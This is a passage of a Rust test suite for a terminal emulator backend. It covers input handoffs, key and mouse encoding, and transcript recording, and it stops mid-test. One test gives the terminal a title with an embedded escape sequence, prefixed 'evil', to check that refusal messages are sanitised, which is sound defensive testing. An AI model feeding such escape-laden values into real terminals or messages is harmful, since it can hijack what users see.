fn a_mouse_button_released_after_reporting_ends_is_no_failure() {
    let (mut worker, events) = capture_worker();
    worker.test_write_budget = Some(0);
    worker.terminal.vt_write(b"\x1b[?1000h\x1b[?1006h");
    let click = |action| {
        Command::Mouse(MouseInput {
            action,
            button: Some(MouseButton::Left),
            modifiers: KeyModifiers::default(),
            x: 25.0,
            y: 45.0,
            screen_width: 800,
            screen_height: 600,
            cell_width: 10,
            cell_height: 20,
            any_button_pressed: action != MouseAction::Release,
        })
    };
    worker.handle_command(click(MouseAction::Press));
    let sent = worker.pending_input.len();
    assert_ne!(sent, 0);
    worker.pending_input.consume(sent);
    assert!(worker.pending_input.owes_release());

    worker.terminal.vt_write(b"\x1b[?1006l\x1b[?1000l");
    worker.handle_command(click(MouseAction::Release));
    assert!(worker.pending_input.is_empty());
    assert!(!worker.pending_input.has_held_input());
    assert!(
        !events
            .try_iter()
            .any(|event| matches!(event, TerminalEvent::Error { .. }))
    );
    worker.run();
}

/// The control a handle sent, without its admission wrapper.
fn unwrapped(command: &Command) -> &Command {
    match command {
        Command::Admitted { command, .. } => unwrapped(command),
        command => command,
    }
}

/// Carries to nowhere, which fails only after the drain checks have passed,
/// and returns the refusal.
fn carry_refusal(worker: &mut Worker) -> Option<String> {
    let (reply, carried) = crossbeam_channel::bounded(1);
    worker.handle_command(Command::Carry {
        socket: PathBuf::from("/nonexistent/carry.sock"),
        reply,
    });
    carried.recv_timeout(Duration::from_secs(5)).unwrap().err()
}

/// What a modifier leaves behind when a shortcut held with it moves focus to
/// another tab, and the release goes to that tab: a hold whose press was
/// never written, which nothing else would ever forget.
fn press_a_modifier_and_move_focus(worker: &mut Worker) {
    worker.handle_command(Command::Key(key_input(
        KeyAction::Press,
        TerminalKey::Unidentified,
        None,
        None,
    )));
    assert!(worker.pending_input.is_empty());
    assert!(worker.pending_input.has_held_input());
}

#[test]
fn a_modifier_whose_release_went_to_another_view_does_not_hold_back_a_carry() {
    let (mut worker, _) = capture_worker();
    press_a_modifier_and_move_focus(&mut worker);

    // This worker has no holder to detach into: the carry fails there, and
    // only there.
    let error = carry_refusal(&mut worker).expect("there is no holder to detach into");
    assert!(
        !error.contains("cannot be checkpointed"),
        "a press the child never saw held back the carry: {error}"
    );
    assert!(!worker.pending_input.has_held_input());
    assert!(worker.input_drained_for_handoff().is_ok());
    worker.run();
}

#[test]
fn a_hold_is_not_released_ahead_of_earlier_input_a_refused_handoff_keeps() {
    let (mut worker, _) = capture_worker();
    worker.test_write_budget = Some(0);
    worker.terminal.vt_write(b"\x1b[>2u");
    let arrow = |action| Command::Key(key_input(action, TerminalKey::ArrowDown, None, None));
    worker.handle_command(arrow(KeyAction::Press));
    worker.pending_input.consume(b"\x1b[1;1:1B".len());
    // A repeat the worker accepted but has not encoded yet.
    worker.retained_commands.push_back(arrow(KeyAction::Repeat));

    let error = worker.release_holds_for_handoff().unwrap_err();
    assert!(error.contains("still pending"), "{error}");
    assert!(
        worker.pending_input.is_empty(),
        "a release overtook the repeat"
    );
    assert!(worker.pending_input.has_held_input());

    // The repeat still belongs to the held press, and the release follows it.
    let repeat = worker.retained_commands.pop_front().unwrap();
    worker.handle_command(repeat);
    assert_eq!(worker.pending_input.front(), b"\x1b[1;1:2B");
    worker.pending_input.consume(b"\x1b[1;1:2B".len());
    worker.handle_command(arrow(KeyAction::Release));
    assert_eq!(worker.pending_input.front(), b"\x1b[1;1:3B");
    worker.pending_input.consume(b"\x1b[1;1:3B".len());
    assert!(!worker.pending_input.has_held_input());
    worker.run();
}

/// A raw-mode child that reports key events and records what it reads until
/// `END`, in `received`.
const RECORDING_KEY_CHILD: &str = r#"
import os, pathlib, tty
tty.setraw(0)
os.write(1, b'\x1b[>2uHOLD_READY')
received = bytearray()
while not received.endswith(b'END'): received.extend(os.read(0, 4096))
pathlib.Path('received.tmp').write_bytes(received)
os.replace('received.tmp', 'received')
while True: os.read(0, 4096)
"#;

fn received_by_recording_child(worker: &mut Worker) -> String {
    let deadline = Instant::now() + crate::test_timing::EVENTUALLY;
    loop {
        worker.flush_pty_input();
        if let Ok(bytes) = fs::read("received") {
            return String::from_utf8_lossy(&bytes).into_owned();
        }
        assert!(
            Instant::now() < deadline,
            "the child did not read its input"
        );
        thread::sleep(Duration::from_millis(5));
    }
}

#[test]
fn each_release_once_around_a_failed_carry() {
    if isolated_input_case("each_release_once_around_a_failed_carry") {
        return;
    }
    let (mut worker, handle, mut root) = input_handoff_worker(RECORDING_KEY_CHILD);
    observe_worker_marker(&mut worker, b"HOLD_READY");
    let arrow = |action| key_input(action, TerminalKey::ArrowDown, None, None);
    let page = |action| key_input(action, TerminalKey::PageDown, None, None);

    // PageDown's release waits in the cleanup mailbox, and ArrowDown's view
    // went away without one. The carry refuses before settling anything:
    // releasing ArrowDown here would overtake PageDown's release.
    handle.key(page(KeyAction::Press)).unwrap();
    worker.handle_command(worker.commands.try_recv().unwrap());
    handle.key(arrow(KeyAction::Press)).unwrap();
    worker.handle_command(worker.commands.try_recv().unwrap());
    handle.key(page(KeyAction::Release)).unwrap();
    assert_eq!(worker.published.cleanup_commands.lock().unwrap().len(), 1);
    let refused = carry_refusal(&mut worker).unwrap();
    assert!(refused.contains("input or control sent to it"), "{refused}");
    assert!(worker.pending_input.has_held_input());
    worker.handle_command(worker.published.take_cleanup_command(true).unwrap());

    // Through the handle, as the daemon carries. Once the carry is admitted
    // the view's release is refused, the carry releases ArrowDown itself,
    // then fails to detach.
    let failed = thread::scope(|scope| {
        let carrier = handle.clone();
        let carry = scope.spawn(move || carrier.carry(PathBuf::from("/nonexistent/carry.sock")));
        let command = worker
            .commands
            .recv_timeout(crate::test_timing::EVENTUALLY)
            .unwrap();
        assert!(matches!(unwrapped(&command), Command::Carry { .. }));
        assert!(matches!(
            handle.key(arrow(KeyAction::Release)),
            Err(TerminalSendError::Closed)
        ));
        assert!(!worker.handle_command(command));
        carry.join().unwrap().err().unwrap()
    });
    assert!(!failed.contains("cannot be checkpointed"), "{failed}");
    assert!(!worker.pending_input.has_held_input());

    // Input reopens once the reader is back. The view's release, sent
    // again, adds nothing; later input works.
    let deadline = Instant::now() + crate::test_timing::EVENTUALLY;
    while !worker.resume_reader_after_refusal()
        && worker.published.input_order.lock().unwrap().handoff
    {
        assert!(Instant::now() < deadline, "the reader did not resume");
        thread::sleep(Duration::from_millis(5));
    }
    handle.key(arrow(KeyAction::Release)).unwrap();
    assert!(worker.published.cleanup_commands.lock().unwrap().is_empty());
    worker.handle_command(worker.commands.try_recv().unwrap());
    handle.input(b"END".to_vec()).unwrap();
    worker.handle_command(worker.commands.try_recv().unwrap());

    assert_eq!(
        received_by_recording_child(&mut worker),
        "\x1b[6~\x1b[1;1:1B\x1b[6;1:3~\x1b[1;1:3BEND"
    );
    worker.published.request_shutdown();
    finish_captured_input_worker(worker, &handle, &mut root);
}

#[test]
fn a_cancelled_input_handoff_resumes_with_its_holds_already_released() {
    if isolated_input_case("a_cancelled_input_handoff_resumes_with_its_holds_already_released") {
        return;
    }
    let (mut worker, handle, mut root) = input_handoff_worker(RECORDING_KEY_CHILD);
    observe_worker_marker(&mut worker, b"HOLD_READY");
    let arrow = |action| key_input(action, TerminalKey::ArrowDown, None, None);
    handle.key(arrow(KeyAction::Press)).unwrap();
    worker.handle_command(worker.commands.try_recv().unwrap());

    // The update's cut releases the hold its view will never release.
    let token = Arc::new(AtomicBool::new(true));
    let (resumed, resumption) = crossbeam_channel::bounded(1);
    thread::scope(|scope| {
        let preparer = handle.clone();
        let cut = token.clone();
        let prepared = scope.spawn(move || preparer.prepare_input_handoff(cut, resumed));
        let command = worker
            .commands
            .recv_timeout(crate::test_timing::EVENTUALLY)
            .unwrap();
        assert!(matches!(
            unwrapped(&command),
            Command::PrepareInputHandoff { .. }
        ));
        worker.handle_command(command);
        prepared.join().unwrap().unwrap();
    });
    assert!(!worker.pending_input.has_held_input());
    assert!(matches!(
        handle.key(arrow(KeyAction::Release)),
        Err(TerminalSendError::Closed)
    ));

    // The update is declined: the terminal resumes here with the key up.
    handle.cancel_input_handoff(&token);
    let deadline = Instant::now() + crate::test_timing::EVENTUALLY;
    while !worker.resume_cancelled_input_handoff() {
        assert!(Instant::now() < deadline, "the cut did not resume");
        thread::sleep(Duration::from_millis(5));
    }
    resumption
        .recv_timeout(crate::test_timing::EVENTUALLY)
        .unwrap()
        .unwrap();
    handle.key(arrow(KeyAction::Release)).unwrap();
    worker.handle_command(worker.commands.try_recv().unwrap());
    handle.input(b"END".to_vec()).unwrap();
    worker.handle_command(worker.commands.try_recv().unwrap());

    assert_eq!(
        received_by_recording_child(&mut worker),
        "\x1b[1;1:1B\x1b[1;1:3BEND"
    );
    worker.published.request_shutdown();
    finish_captured_input_worker(worker, &handle, &mut root);
}

#[test]
fn a_refusal_quotes_only_a_short_printable_title() {
    let (mut worker, _) = capture_worker();
    worker.display_title = format!("evil\x1b]0;x\x07{}", "y".repeat(200));
    worker
        .retained_commands
        .push_back(Command::Input(b"x".to_vec()));
    let error = worker.input_drained_for_handoff().unwrap_err();
    assert!(!error.chars().any(char::is_control), "{error:?}");
    assert!(error.contains("\u{2026}\u{201d}"), "{error}");
    assert!(error.len() < 200, "{error}");
    worker.retained_commands.clear();
    worker.run();
}

#[test]
fn a_refusal_names_the_terminal_by_its_visible_title() {
    let (mut worker, _) = capture_worker();
    let mut named = |title: &str| {
        worker.display_title = title.into();
        worker.handoff_name()
    };
    assert_eq!(named(""), "A terminal");
    // Nothing visible is left of a title of format characters and spacing.
    assert_eq!(named(" \t\u{200b}\u{feff}\u{2028} "), "A terminal");
    // Spacing becomes a space, and invisible or reordering characters go.
    assert_eq!(
        named(" a\tb\u{200b}\u{200e}c\u{2028}d\u{202e}e\u{2067}f\n"),
        "Terminal \u{201c}a bc def\u{201d}"
    );
    let full = "\u{e9}".repeat(48);
    assert_eq!(named(&full), format!("Terminal \u{201c}{full}\u{201d}"));
    assert_eq!(
        named(&format!("{full}x")),
        format!("Terminal \u{201c}{full}\u{2026}\u{201d}")
    );
    worker.run();
}

#[test]
fn a_held_key_in_a_release_reporting_protocol_is_released_before_a_handoff() {
    let (mut worker, _) = capture_worker();
    worker.test_write_budget = Some(0);
    worker.terminal.vt_write(b"\x1b[>2u");
    let arrow = |action| Command::Key(key_input(action, TerminalKey::ArrowDown, None, None));
    worker.handle_command(arrow(KeyAction::Press));
    assert_eq!(worker.pending_input.front(), b"\x1b[1;1:1B");
    worker.pending_input.consume(b"\x1b[1;1:1B".len());

    // The child saw the press and is owed its release, which no later owner
    // could send: send it now.
    worker.settle_holds_for_handoff();
    assert_eq!(worker.pending_input.front(), b"\x1b[1;1:3B");
    assert!(worker.input_drained_for_handoff().is_err());
    worker.pending_input.consume(b"\x1b[1;1:3B".len());
    assert!(!worker.pending_input.has_held_input());
    assert!(worker.input_drained_for_handoff().is_ok());

    // The view's own release, arriving late, owes nothing more.
    worker.handle_command(arrow(KeyAction::Release));
    assert!(worker.pending_input.is_empty());
    worker.run();
}

#[test]
fn a_held_key_whose_protocol_no_longer_reports_releases_is_forgotten_before_a_handoff() {
    let (mut worker, _) = capture_worker();
    worker.test_write_budget = Some(0);
    worker.terminal.vt_write(b"\x1b[>2u");
    let arrow = |action| Command::Key(key_input(action, TerminalKey::ArrowDown, None, None));
    worker.handle_command(arrow(KeyAction::Press));
    worker.pending_input.consume(b"\x1b[1;1:1B".len());
    worker.terminal.vt_write(b"\x1b[<u");

    worker.settle_holds_for_handoff();
    assert!(worker.pending_input.is_empty());
    assert!(!worker.pending_input.has_held_input());
    assert!(worker.input_drained_for_handoff().is_ok());
    worker.run();
}

#[test]
fn a_held_mouse_button_is_released_where_it_was_pressed_before_a_handoff() {
    let (mut worker, _) = capture_worker();
    worker.test_write_budget = Some(0);
    worker.terminal.vt_write(b"\x1b[?1000h\x1b[?1006h");
    let press = MouseInput {
        action: MouseAction::Press,
        button: Some(MouseButton::Left),
        modifiers: KeyModifiers::default(),
        x: 25.0,
        y: 45.0,
        screen_width: 800,
        screen_height: 600,
        cell_width: 10,
        cell_height: 20,
        any_button_pressed: true,
    };
    worker.handle_command(Command::Mouse(press));
    assert_eq!(worker.pending_input.front(), b"\x1b[<0;3;3M");
    worker.pending_input.consume(b"\x1b[<0;3;3M".len());

    worker.settle_holds_for_handoff();
    assert_eq!(worker.pending_input.front(), b"\x1b[<0;3;3m");
    worker.pending_input.consume(b"\x1b[<0;3;3m".len());
    assert!(worker.input_drained_for_handoff().is_ok());
    worker.run();
}

/// The bytes a program reads for each report, in the mode that follows drags
/// (1002) and the one that also follows a pointer with no button held (1003).
#[test]
fn a_drag_and_the_side_buttons_reach_the_program_as_what_they_are() {
    let report = |mode: &[u8], action, button, held| {
        let (mut worker, _) = capture_worker();
        worker.test_write_budget = Some(0);
        worker.terminal.vt_write(mode);
        worker.handle_command(Command::Mouse(MouseInput {
            action,
            button,
            modifiers: KeyModifiers::default(),
            x: 25.0,
            y: 45.0,
            screen_width: 800,
            screen_height: 600,
            cell_width: 10,
            cell_height: 20,
            any_button_pressed: held,
        }));
        let bytes = worker.pending_input.front().to_vec();
        if !bytes.is_empty() {
            worker.pending_input.consume(bytes.len());
        }
        worker.run();
        String::from_utf8(bytes).unwrap()
    };
    let drags = b"\x1b[?1002h\x1b[?1006h";
    let motion = b"\x1b[?1003h\x1b[?1006h";
    for mode in [drags, motion] {
        for (button, expected) in [
            (MouseButton::Left, "\x1b[<32;3;3M"),
            (MouseButton::Middle, "\x1b[<33;3;3M"),
            (MouseButton::Right, "\x1b[<34;3;3M"),
        ] {
            assert_eq!(
                report(mode, MouseAction::Motion, Some(button), true),
                expected
            );
        }
    }
    assert_eq!(report(drags, MouseAction::Motion, None, false), "");
    assert_eq!(
        report(motion, MouseAction::Motion, None, false),
        "\x1b[<35;3;3M"
    );
    for (button, expected) in [
        (MouseButton::Back, "\x1b[<128;3;3M"),
        (MouseButton::Forward, "\x1b[<129;3;3M"),
        (MouseButton::WheelUp, "\x1b[<64;3;3M"),
        (MouseButton::WheelDown, "\x1b[<65;3;3M"),
    ] {
        assert_eq!(
            report(motion, MouseAction::Press, Some(button), true),
            expected
        );
    }
}

#[test]
fn a_press_still_queued_keeps_its_hold_and_the_refusal_names_the_terminal() {
    let (mut worker, _) = capture_worker();
    worker.test_write_budget = Some(0);
    worker.display_title = "agy".into();
    worker.terminal.vt_write(b"\x1b[>2u");
    worker.handle_command(Command::Key(key_input(
        KeyAction::Press,
        TerminalKey::ArrowDown,
        None,
        None,
    )));

    // Its press has not been written, so its release is not yet owed.
    worker.settle_holds_for_handoff();
    assert_eq!(worker.pending_input.front(), b"\x1b[1;1:1B");
    assert!(worker.pending_input.has_held_input());
    let error = worker.input_drained_for_handoff().unwrap_err();
    assert!(error.contains("\u{201c}agy\u{201d}"), "{error}");
    assert!(error.contains("still pending"), "{error}");
    worker.run();
}

#[test]
fn event_reporting_protocol_preserves_repeat_semantics() {
    let mut terminal = Terminal::new(TerminalOptions {
        cols: 80,
        rows: 24,
        max_scrollback: 1_000,
    })
    .unwrap();
    terminal.vt_write(b"\x1b[>2u");
    assert!(
        terminal
            .kitty_keyboard_flags()
            .unwrap()
            .contains(key::KittyKeyFlags::REPORT_EVENTS)
    );
    let mut encoder = KeyEncoder::new().unwrap();

    let press = encode_key_input(
        &terminal,
        &mut encoder,
        key_input(KeyAction::Press, TerminalKey::ArrowDown, None, None),
    )
    .unwrap();
    let repeat = encode_key_input(
        &terminal,
        &mut encoder,
        key_input(KeyAction::Repeat, TerminalKey::ArrowDown, None, None),
    )
    .unwrap();

    assert_eq!(press, b"\x1b[1;1:1B");
    assert_eq!(repeat, b"\x1b[1;1:2B");
}

/// A generation the subscriber has not acknowledged must not silence the
/// next one. `capture_if_ready` is what holds this protocol to one wake
/// per drawn frame, so the announcement itself must not also wait for a
/// draw: an edge the callback dropped - a repaint broadcast while no
/// subscriber was visible - would otherwise freeze the terminal until
/// something unrelated repainted it.
#[test]
fn each_published_generation_is_announced_once_without_an_acknowledgement() {
    let wakes = Arc::new(AtomicUsize::new(0));
    let published = test_published(true, Arc::clone(&wakes));

    published.publish(snapshot(1));
    published.publish(snapshot(2));
    assert_eq!(wakes.load(Ordering::SeqCst), 2);

    // Acknowledging returns capture credit and announces nothing.
    published.acknowledge(2);
    assert_eq!(wakes.load(Ordering::SeqCst), 2);
    assert_eq!(published.capture_rx.try_recv(), Ok(()));
}

#[test]
fn hidden_publication_suppresses_visual_wakes() {
    let wakes = Arc::new(AtomicUsize::new(0));
    let published = test_published(false, Arc::clone(&wakes));

    published.publish(snapshot(1));

    assert_eq!(published.snapshot.load().generation, 1);
    assert_eq!(wakes.load(Ordering::SeqCst), 0);
}

#[test]
fn visibility_reveal_emits_latest_snapshot_once() {
    let wakes = Arc::new(AtomicUsize::new(0));
    let published = test_published(false, Arc::clone(&wakes));
    published.publish(snapshot(4));

    published.visible.store(true, Ordering::Release);
    published.request_wake(4);
    published.request_wake(4);

    assert_eq!(wakes.load(Ordering::SeqCst), 1);
}

#[test]
fn transcript_writer_privatizes_storage_and_preserves_append_behavior() {
    let root = tempdir().unwrap();
    let directory = root.path().join("transcripts");
    fs::create_dir(&directory).unwrap();
    fs::set_permissions(&directory, fs::Permissions::from_mode(0o755)).unwrap();
    let path = directory.join("terminal.log");
    fs::write(&path, b"before\n").unwrap();
    fs::set_permissions(&path, fs::Permissions::from_mode(0o644)).unwrap();

    let writer = TranscriptWriter::start(path.clone(), TerminalId::new(), 1 << 20).unwrap();
    writer.send(b"after\n".to_vec()).unwrap();
    writer.finish();

    assert_eq!(fs::read(&path).unwrap(), b"before\nafter\n");
    assert_eq!(
        fs::metadata(&directory).unwrap().permissions().mode() & 0o777,
        0o700
    );
    assert_eq!(
        fs::metadata(&path).unwrap().permissions().mode() & 0o777,
        0o600
    );
}

#[test]
fn transcript_output_reaches_disk_without_an_orderly_finish() {
    let root = tempdir().unwrap();
    let directory = root.path().join("transcripts");
    fs::create_dir(&directory).unwrap();
    let path = directory.join("terminal.log");
    let writer = TranscriptWriter::start(path.clone(), TerminalId::new(), 1 << 20).unwrap();
    writer.send(b"output before the crash\n".to_vec()).unwrap();
    let deadline = Instant::now() + Duration::from_secs(10);
    while fs::read(&path).unwrap() != b"output before the crash\n" {
        assert!(Instant::now() < deadline, "the output stayed in memory");
        thread::sleep(Duration::from_millis(5));
    }
    writer.finish();
}

/// An agent redraws its status line ten times a second for as long as it works.
#[test]
fn a_terminal_that_keeps_printing_is_recorded_once_an_interval() {
    let root = tempdir().unwrap();
    let path = root.path().join("transcripts/terminal.log");
    let writer = TranscriptWriter::start(path.clone(), TerminalId::new(), 1 << 20).unwrap();
    let recorded = |expected: &[u8]| {
        crate::test_timing::eventually("recorded output", || {
            fs::read(&path).is_ok_and(|recorded| recorded == expected)
        });
    };
    let started = Instant::now();
    writer.send(b"first".to_vec()).unwrap();
    recorded(b"first");
    let mut expected = b"first".to_vec();
    for frame in 0..20 {
        let frame = format!("\rframe {frame}").into_bytes();
        expected.extend_from_slice(&frame);
        writer.send(frame).unwrap();
        thread::sleep(Duration::from_millis(5));
    }
    let meanwhile = fs::read(&path).unwrap();
    if started.elapsed() < transcript::INTERVAL {
        assert_eq!(meanwhile, b"first");
    }
    // Without anything else being printed, or the terminal letting go.
    recorded(&expected);
    writer.finish();
    assert_eq!(fs::read(&path).unwrap(), expected);
}

/// Small pieces come faster than a busy disk writes them, and count for what
/// they hold rather than for how many they are.
#[test]
fn a_transcript_records_small_output_faster_than_its_disk() {
    let root = tempdir().unwrap();
    let path = root.path().join("transcripts/terminal.log");
    let writer = TranscriptWriter::start(path.clone(), TerminalId::new(), 1 << 20).unwrap();
    let mut expected = Vec::new();
    for line in 0..20_000 {
        let line = format!("line {line:06}\r\n").into_bytes();
        expected.extend_from_slice(&line);
        writer.send(line).unwrap();
    }
    writer.finish();
    assert!(
        fs::read(&path).unwrap() == expected,
        "the transcript lost output"
    );
}

#[test]
fn transcript_writer_creates_private_storage() {
    let root = tempdir().unwrap();
    let directory = root.path().join("new-transcripts");
    let path = directory.join("terminal.log");

    TranscriptWriter::start(path.clone(), TerminalId::new(), 1 << 20)
        .unwrap()
        .finish();

    assert_eq!(
        fs::metadata(&directory).unwrap().permissions().mode() & 0o777,
        0o700
    );
    assert_eq!(
        fs::metadata(&path).unwrap().permissions().mode() & 0o777,
        0o600
    );
}

fn numbered_lines(lines: std::ops::Range<usize>) -> Vec<u8> {
    lines
        .flat_map(|line| format!("line {line:06}\r\n").into_bytes())
        .collect()
}

#[test]
fn a_full_transcript_keeps_the_newest_output_and_outlives_pruning() {
    use crate::persistence::{
        StateStore, TranscriptListing, TranscriptOwners, TranscriptRetention,
    };
    use crate::{model::BootId, terminal::DEFAULT_TRANSCRIPT_MAX_BYTES};
    use std::collections::HashSet;

    let root = tempdir().unwrap();
    let directory = root.path().join("transcripts");
    let terminal = TerminalId::new();
    let path = directory.join(format!("{terminal}.log"));
    let limit = DEFAULT_TRANSCRIPT_MAX_BYTES;
    let printed = numbered_lines(0..100_000);
    assert!(printed.len() as u64 > limit);

    let writer = TranscriptWriter::start(path.clone(), terminal, limit).unwrap();
    for piece in printed.chunks(1000) {
        writer.send(piece.to_vec()).unwrap();
    }
    writer.finish();

    let content = fs::read(&path).unwrap();
    assert!(content.len() as u64 <= limit);
    let kept = content.strip_prefix(TRANSCRIPT_TRUNCATED_MARKER).unwrap();
    assert!(kept.len() as u64 > limit / 4);
    assert!(kept.starts_with(b"line "), "it starts at a line's start");
    assert!(printed.ends_with(kept));

    let store = StateStore::open(root.path().join("window.sqlite3"), BootId::new("boot")).unwrap();
    let report = store
        .prune_transcripts(
            TranscriptListing::scan(&directory).unwrap(),
            TranscriptOwners {
                saved: HashSet::from([terminal.to_string()]),
                every_window_read: true,
                ..TranscriptOwners::default()
            },
            TranscriptRetention::default(),
        )
        .unwrap();
    assert_eq!(report.removed(), 0);

    let reopened = TranscriptWriter::start(path.clone(), terminal, limit).unwrap();
    reopened.send(b"after\r\n".to_vec()).unwrap();
    reopened.finish();
    assert_eq!(
        fs::read(&path).unwrap(),
        [content.as_slice(), b"after\r\n"].concat()
    );
}

/// Such as one an earlier cagents stopped recording at its size.
#[test]
fn a_transcript_over_its_size_makes_room_for_new_output() {
    let root = tempdir().unwrap();
    let path = root.path().join("terminal.log");
    fs::write(&path, numbered_lines(0..100)).unwrap();

    let writer = TranscriptWriter::start(path.clone(), TerminalId::new(), 256).unwrap();
    writer.send(b"new\r\n".to_vec()).unwrap();
    writer.finish();

    // 128 bytes, less the start of a line cut in two.
    let expected = [
        TRANSCRIPT_TRUNCATED_MARKER,
        &numbered_lines(91..100),
        b"new\r\n",
    ]
    .concat();
    assert_eq!(
        String::from_utf8(fs::read(&path).unwrap()).unwrap(),
        String::from_utf8(expected).unwrap()
    );
}

/// The size output was printed at outlives what named it.
#[test]
fn a_full_transcript_still_says_how_wide_its_terminal_was() {
    let root = tempdir().unwrap();
    let path = root.path().join("terminal.log");
    let writer = TranscriptWriter::start(path.clone(), TerminalId::new(), 4096).unwrap();
    writer
        .send_size(TerminalSize {
            columns: 180,
            rows: 50,
            cell_width_px: 1,
            cell_height_px: 1,
        })
        .unwrap();
    // Recorded first, so what the writer skips below doesn't hold it.
    let deadline = Instant::now() + Duration::from_secs(30);
    while fs::read(&path).unwrap().is_empty() {
        assert!(Instant::now() < deadline, "the size was never recorded");
        thread::sleep(Duration::from_millis(5));
    }
    writer.send(numbered_lines(0..1000)).unwrap();
    writer.finish();
    let content = fs::read(&path).unwrap();
    let kept = content.strip_prefix(TRANSCRIPT_TRUNCATED_MARKER).unwrap();
    let (length, size) = transcript::opening_size(kept).unwrap();
    assert_eq!(size, (180, 50));
    assert!(numbered_lines(0..1000).ends_with(&kept[length..]));
}

/// A shell session whose transcript is `directory`'s, in place of `other`.
fn recorded_session(
    script: &str,
    directory: &std::path::Path,
    other: Option<&TerminalSession>,
) -> TerminalSession {
    let mut session = shell_session(script);
    session.transcript_path = Some(directory.join(format!("{}.log", session.id)));
    session.predecessor = other.map(|other| other.id);
    session
}

fn prior(session: &TerminalSession) -> Option<String> {
    let options = TerminalOptions {
        cols: 80,
        rows: 5,
        max_scrollback: 1 << 20,
    };
    prior_output::PriorOutput::read(session, options)
        .map(|prior| String::from_utf8(prior.drawn).unwrap())
}

#[test]
fn a_terminal_started_in_place_of_another_shows_what_that_printed() {
    let root = tempdir().unwrap();
    let directory = root.path().join("transcripts");
    let run = |script: &str, other: Option<&TerminalSession>, shows: &str| {
        let session = recorded_session(script, &directory, other);
        let handle =
            TerminalHandle::spawn(session.clone(), TerminalConfig::default(), |_| {}).unwrap();
        let screen = wait_for_text(&handle, shows);
        drop(handle);
        let path = session.transcript_path.clone().unwrap();
        crate::test_timing::wait_for("the terminal to have recorded its output", || {
            fs::read_to_string(&path)
                .is_ok_and(|log| log.contains(shows))
                .then_some(())
        });
        (session, screen)
    };
    let (first, screen) = run("echo first; exec sleep 60", None, "first");
    assert!(!screen.contains("started again"), "{screen}");
    let (second, screen) = run("echo second; exec sleep 60", Some(&first), "second");
    let place = |text: &str| {
        screen
            .find(text)
            .unwrap_or_else(|| panic!("{text}: {screen}"))
    };
    assert!(place("first") < place("from before this terminal started again"));
    assert!(place("started again") < place("second"));
    // The second recorded what it showed, so its own successor shows both.
    let (_, screen) = run("echo third; exec sleep 60", Some(&second), "third");
    assert!(screen.contains("first"), "{screen}");
    assert_eq!(screen.matches("started again").count(), 2, "{screen}");
}

#[test]
fn a_shell_starts_again_in_the_folder_it_was_in_last() {
    let root = tempdir().unwrap();
    let (first, last) = (root.path().join("first"), root.path().join("my last"));
    fs::create_dir(&first).unwrap();
    fs::create_dir(&last).unwrap();
    let other = recorded_session("exit", root.path(), None);
    let url = |directory| url::Url::from_directory_path(directory).unwrap();
    let printed = format!(
        "\x1b]7;{}\x07$ cd\r\n\x1b]7;{}\x1b\\$ ssh elsewhere\r\n\x1b]7;file://elsewhere.invalid/tmp\x07$ ",
        url(&first),
        url(&last),
    );
    crate::secure_file::open_private_append_file(other.transcript_path.as_ref().unwrap())
        .unwrap()
        .write_all(printed.as_bytes())
        .unwrap();
    let mut again = recorded_session("exit", root.path(), Some(&other));
    // A command runs again where it ran.
    assert_eq!(prior_output::last_directory(&again), None);
    again.launch.arguments.clear();
    assert_eq!(prior_output::last_directory(&again), Some(last.join("")));
    // One another user owns, as after `sudo -s`, would not start at all.
    if unsafe { libc::geteuid() } != 0 {
        fs::set_permissions(&last, fs::Permissions::from_mode(0o000)).unwrap();
        assert_eq!(prior_output::last_directory(&again), None);
    }
    fs::remove_dir(&last).unwrap();
    // What it printed itself since is newer.
    crate::secure_file::open_private_append_file(again.transcript_path.as_ref().unwrap())
        .unwrap()
        .write_all(format!("\x1b]7;{}\x07$ ", url(&first)).as_bytes())
        .unwrap();
    assert_eq!(prior_output::last_directory(&again), Some(first.join("")));
    fs::remove_dir(&first).unwrap();
    assert_eq!(prior_output::last_directory(&again), None);
}

#[test]
fn earlier_output_leaves_out_what_was_cleared_and_full_screen_programs() {
    let root = tempdir().unwrap();
    let earlier = |printed: &[u8]| {
        let other = recorded_session("exit", root.path(), None);
        let log = other.transcript_path.as_ref().unwrap();
        crate::secure_file::open_private_append_file(log)
            .unwrap()
            .write_all(printed)
            .unwrap();
        prior(&recorded_session("exit", root.path(), Some(&other)))
    };
    let shown = earlier(b"$ vim\r\n\x1b[?1049h\x1b[Hdrawn\x1b[?1049l$ ls\r\n").unwrap();
    assert!(
        shown.contains("$ vim") && shown.contains("$ ls"),
        "{shown:?}"
    );
    assert!(!shown.contains("drawn"), "{shown:?}");
    // The power went while the program filled the screen.
    let shown = earlier(b"$ vim\r\n\x1b[?1049h\x1b[Hdrawn").unwrap();
    assert!(
        shown.contains("$ vim") && !shown.contains("drawn"),
        "{shown:?}"
    );
    // It has drawn more than is read again.
    let drawn = b"drawn\r\n".repeat(100_000);
    let shown = earlier(&[b"$ htop\r\n\x1b[?1049h", drawn.as_slice()].concat()).unwrap();
    assert!(
        shown.contains("$ htop") && !shown.contains("drawn"),
        "{shown:?}"
    );
    // One that leaves a screen it never entered draws nothing of its own.
    let shown = earlier(b"$ reset\r\n\x1b[?1049l$ ls\r\n").unwrap();
    assert!(shown.contains("$ reset") && shown.contains("$ ls"));
    // Its start is no longer recorded.
    let shown =
        earlier(&[TRANSCRIPT_TRUNCATED_MARKER, b"drawn\x1b[?1049l$ ls\r\n"].concat()).unwrap();
    assert!(
        shown.contains("$ ls") && !shown.contains("drawn"),
        "{shown:?}"
    );
    let shown = earlier(b"old\r\n\x1b[H\x1b[2J\x1b[3J$ new\r\n").unwrap();
    assert!(
        shown.contains("$ new") && !shown.contains("old"),
        "{shown:?}"
    );
    // Neither a title nor a request for one reaches the new terminal.
    let shown = earlier(b"\x1b]2;title\x07\x1b[c\x1b[?2004hplain\r\n").unwrap();
    assert!(shown.contains("plain"), "{shown:?}");
    assert!(
        !shown.contains("title") && !shown.contains("[c") && !shown.contains("2004"),
        "{shown:?}"
    );
    assert_eq!(earlier(b"old\r\n\x1b[H\x1b[2J\x1b[3J"), None);
    assert_eq!(earlier(b""), None);
}

/// Its lines wrap again at the width of the pane they are shown in, with what
/// was set apart in them where it was.
#[test]
fn earlier_output_from_a_wider_pane_keeps_its_lines() {
    let root = tempdir().unwrap();
    let line = "0123456789".repeat(11);
    let size = |columns| TerminalSize {
        columns,
        rows: 5,
        cell_width_px: 1,
        cell_height_px: 1,
    };
    for last in [120, 60] {
        let other = recorded_session("exit", root.path(), None);
        let log = other.transcript_path.clone().unwrap();
        let writer = TranscriptWriter::start(log, other.id, 1 << 20).unwrap();
